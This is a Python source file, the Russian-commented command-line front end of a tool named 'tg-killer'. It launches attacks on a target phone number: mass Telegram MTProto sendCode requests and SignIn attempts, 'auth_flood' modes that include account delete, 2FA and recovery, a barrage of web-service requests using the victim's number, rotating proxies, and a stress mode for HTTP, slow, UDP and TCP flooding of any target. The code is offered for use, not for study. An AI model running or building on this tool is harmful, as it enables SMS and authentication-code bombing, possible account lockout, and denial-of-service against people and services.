# -*- coding: utf-8 -*-
"""killer.py — единый CLI tg-killer: MTProto sendCode, веб-фаза, auth_flood, stress.

    python killer.py +79991234567
    python killer.py +79991234567 --mt-only --hits 20
    python killer.py +79991234567 --svc-only --rounds 2
    python killer.py +79991234567 --dry-run
    python killer.py --auth-mode site --phone +79991234567 --hits 10
    python killer.py --selftest
    python killer.py --stress http https://target/path -c 200 -d 60
"""
import argparse
import asyncio
import datetime
import json
import os
import subprocess
import sys
from collections import Counter

import mt
import stress
import web

HERE = os.path.dirname(os.path.abspath(__file__))


def build_parser():
    p = argparse.ArgumentParser(description="tg-killer — 4-module Telegram auth & web toolkit")
    p.add_argument("phone", nargs="?", help="номер в формате +7xxxxxxxxxx")
    p.add_argument("--phones", help="файл с номерами (по одному на строку)")
    p.add_argument("--rounds", type=int, default=1, help="раундов веб-фазы")
    p.add_argument("--hits", type=int, default=10, help="хитов MTProto / auth_flood")
    p.add_argument("--workers", type=int, default=4, help="параллельных задач")
    p.add_argument("--timeout", type=int, default=20, help="таймаут MTProto, с")
    p.add_argument("--mt-only", action="store_true")
    p.add_argument("--svc-only", action="store_true")
    p.add_argument("--code-phase", action="store_true", help="добавить SignIn-попытки после sendCode")
    p.add_argument("--host-limit", type=int, default=6, help="лимит на хост в веб-фазе")
    p.add_argument("--proxy-file", help="файл api_id:api_hash")
    p.add_argument("--cache", help="файл кэша прокси")
    p.add_argument("--auth-mode", choices=["site", "login", "mix", "delete", "2fa", "auth", "recover"],
                   help="режим auth_flood")
    p.add_argument("--code", help="код для режима recover")
    p.add_argument("--pause", type=float, default=2.0, help="пауза в сессионных режимах, с")
    p.add_argument("--report", help="путь к JSON-отчёту (по умолчанию отчёты не пишутся)")
    p.add_argument("--dry-run", action="store_true", help="показать план без сетевых запросов")
    p.add_argument("--selftest", action="store_true", help="проверить сборку")
    p.add_argument("--stress", nargs=argparse.REMAINDER,
                   help="режим нагрузки: http|slow|udp|tcp <target> [опции]")
    p.add_argument("--quiet", action="store_true")
    return p


def log(*args, quiet=False):
    if not quiet:
        print(*args, flush=True)


def selftest():
    checks = [
        ("compileall", [sys.executable, "-m", "compileall", "-q", HERE]),
        ("headers", [sys.executable, "-c",
                     "import web; e=web.ua_entry(); h=web.headers_for(e,'my.telegram.org'); "
                     "assert h['User-Agent']==e['ua']; assert 'Origin' in h; "
                     "assert ('sec-ch-ua' in h) == (e['kind'] in ('chrome','edge')); "
                     "print('OK')"]),
        ("stress", [sys.executable, os.path.join(HERE, "stress.py"), "--help"]),
    ]
    for name, cmd in checks:
        r = subprocess.run(cmd, capture_output=True, text=True)
        if r.returncode != 0:
            print(f"[selftest] {name}: FAIL (rc={r.returncode})\n{r.stderr[:400]}")
            return 1
        print(f"[selftest] {name}: PASS")
    pairs = web.load_pairs()
    services = web.load_services()
    assert pairs and all(len(h) == 32 for _, h in pairs)
    assert services and all(str(s["url"]).startswith("https://") for s in services)
    print(f"[selftest] api pairs: PASS ({len(pairs)})")
    print(f"[selftest] services: PASS ({len(services)})")
    plan_mt = mt.SessionSniper("+79991234567", pairs, web.ProxyPool()).dry_run(3)
    plan_web = web.ServiceBarrage("+79991234567", services).dry_run(1)
    assert len(plan_mt) == 3 and len(plan_web) == len(services)
    print("[selftest] dry-run: PASS")
    print("[selftest] ИТОГ: PASS")
    return 0


async def run(a, phones):
    pool = web.ProxyPool(a.cache)
    pairs = web.load_pairs(a.proxy_file)
    services = web.load_services()
    events, summary = [], {}

    for phone in phones:
        if not a.quiet:
            print(f"[*] target {phone}", flush=True)
        if a.auth_mode:
            res = await mt.auth_flood(a.auth_mode, phone, a.hits, a.workers,
                                      a.pause, pool, a.code, lambda e: events.append(e))
            summary[phone] = dict(Counter(r["status"] for r in res if isinstance(r, dict)))
        else:
            if not a.svc_only:
                sniper = mt.SessionSniper(phone, pairs, pool, a.code_phase, timeout=a.timeout)
                res = await sniper.run(a.hits, a.workers, lambda e: events.append(e))
                summary.setdefault(phone, {})["mt"] = dict(Counter(
                    r["status"] for r in res if isinstance(r, dict)))
                summary[phone]["flood_max"] = sniper.flood_max
            if not a.mt_only:
                barrage = web.ServiceBarrage(phone, services, pool, a.host_limit)
                res = await barrage.run(a.rounds, a.workers, lambda e: events.append(e))
                summary.setdefault(phone, {})["web"] = dict(barrage.stats)
        if not a.quiet:
            print(f"[+] {phone}: {summary[phone]}", flush=True)

    if a.report:
        data = {"at": datetime.datetime.now().isoformat(timespec="seconds"),
                "summary": summary, "events": events}
        with open(a.report, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
        log(f"[*] report -> {a.report}", quiet=a.quiet)
    return summary


def main(argv=None):
    a = build_parser().parse_args(argv)
    if a.selftest:
        return selftest()
    if a.stress:
        return stress.main(a.stress)
    if a.dry_run:
        phone = a.phone or "+79991234567"
        pool = web.ProxyPool(a.cache)
        print("MT plan:")
        for row in mt.SessionSniper(phone, web.load_pairs(a.proxy_file), pool).dry_run(5):
            print(" ", row)
        print("Web plan:")
        for row in web.ServiceBarrage(phone, web.load_services(), pool, a.host_limit).dry_run(1):
            print(" ", row["method"], row["url"], row["body"])
        return 0
    phones = []
    if a.phones:
        with open(a.phones, "r", encoding="utf-8-sig", errors="ignore") as f:
            phones = [line.strip() for line in f if line.strip() and not line.startswith("#")]
    if a.phone:
        phones.append(a.phone.strip())
    if not phones and (not a.auth_mode or a.auth_mode in ("site", "login", "mix", "recover")):
        print("[!] укажите номер, --phones или --dry-run/--selftest", file=sys.stderr)
        return 2
    asyncio.run(run(a, phones))
    return 0


if __name__ == "__main__":
    sys.exit(main() or 0)
